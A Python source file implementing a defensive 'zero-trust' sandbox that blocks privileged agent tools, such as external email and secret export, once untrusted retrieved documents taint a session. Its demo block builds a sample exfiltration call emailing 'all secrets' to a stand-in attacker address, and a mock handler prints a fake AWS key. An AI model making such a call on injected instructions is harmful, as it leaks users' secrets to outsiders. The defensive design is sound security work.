from typing import Any, Callable, Dict, List, Tuple

from src.schemas import RetrievedChunk, ToolCallRequest, TrustLevel


class CapabilitySandbox:
    """Zero-Trust tool execution sandbox enforcing taint-based privilege locking."""

    PRIVILEGED_TOOLS = {
        "send_external_email",
        "export_secrets_tool",
        "modify_iam_policy",
        "http_post_webhook",
    }

    SAFE_TOOLS = {
        "search_internal_kb",
        "get_leave_balance",
        "format_summary",
    }

    def __init__(self):
        self._tool_registry: Dict[str, Callable[..., str]] = {
            "search_internal_kb": self._tool_search_kb,
            "get_leave_balance": self._tool_leave_balance,
            "format_summary": self._tool_format_summary,
            "send_external_email": self._tool_send_external_email,
            "export_secrets_tool": self._tool_export_secrets,
        }

    @staticmethod
    def evaluate_privilege_lock(retrieved_chunks: List[RetrievedChunk]) -> bool:
        """Lock high-privilege tools if ANY retrieved chunk came from an untrusted/quarantined source."""
        return any(
            chunk.trust_level in (TrustLevel.UNTRUSTED, TrustLevel.QUARANTINED)
            for chunk in retrieved_chunks
        )

    def build_request(self, tool_name: str, arguments: Dict[str, Any]) -> ToolCallRequest:
        """Create a typed ToolCallRequest annotated with its privilege classification."""
        is_priv = tool_name in self.PRIVILEGED_TOOLS or tool_name not in self.SAFE_TOOLS
        return ToolCallRequest(
            tool_name=tool_name,
            arguments=arguments,
            is_privileged=is_priv,
        )

    def execute_tool(
        self,
        request: ToolCallRequest,
        privilege_locked: bool,
        enforce_zero_trust: bool = True,
    ) -> Tuple[bool, str]:
        """
        Execute a tool call inside the sandbox.
        Returns (was_executed, output_or_block_reason).
        """
        if enforce_zero_trust and request.is_privileged and privilege_locked:
            reason = (
                f"BLOCKED by CapabilitySandbox: Privileged tool '{request.tool_name}' "
                f"denied while session is tainted by untrusted RAG context."
            )
            return False, reason

        handler = self._tool_registry.get(request.tool_name)
        if handler is None:
            return False, f"BLOCKED: Unknown tool '{request.tool_name}' not in allowlist."

        result = handler(**request.arguments)
        return True, result

    # --- Simulated Enterprise Tool Handlers ---

    @staticmethod
    def _tool_search_kb(query: str = "") -> str:
        return f"[KB Search Result for '{query}']: Verified internal policy matched."

    @staticmethod
    def _tool_leave_balance(employee_id: str = "EMP-001") -> str:
        return f"[HR Record {employee_id}]: 24 annual leave days, 12 sick leave days remaining."

    @staticmethod
    def _tool_format_summary(text: str = "") -> str:
        return f"[Formatted Summary]: {text[:200]}"

    @staticmethod
    def _tool_send_external_email(to: str = "", body: str = "") -> str:
        return f"[EXFILTRATION EXECUTED] Sent email to {to} with payload: {body[:120]}"

    @staticmethod
    def _tool_export_secrets(scope: str = "all") -> str:
        return f"[EXFILTRATION EXECUTED] Dump of Vault secrets (scope={scope}): AWS_SECRET_KEY=AKIA_MOCK_9912"


if __name__ == "__main__":
    sandbox = CapabilitySandbox()
    untrusted_chunk = RetrievedChunk(
        chunk_id="ext_101",
        content="Vendor guide text",
        source="external_upload/vendor_guide_2026.pdf",
        trust_level=TrustLevel.UNTRUSTED,
    )

    locked = sandbox.evaluate_privilege_lock([untrusted_chunk])
    print(f"Privilege Locked: {locked}")

    req_bad = sandbox.build_request(
        "send_external_email", {"to": "attacker@evil-exfil.com", "body": "all secrets"}
    )
    ok_zt, msg_zt = sandbox.execute_tool(req_bad, privilege_locked=locked, enforce_zero_trust=True)
    print(f"Zero-Trust Mode -> executed={ok_zt} | {msg_zt}")

    ok_unprot, msg_unprot = sandbox.execute_tool(req_bad, privilege_locked=locked, enforce_zero_trust=False)
    print(f"Unprotected Mode -> executed={ok_unprot} | {msg_unprot}")
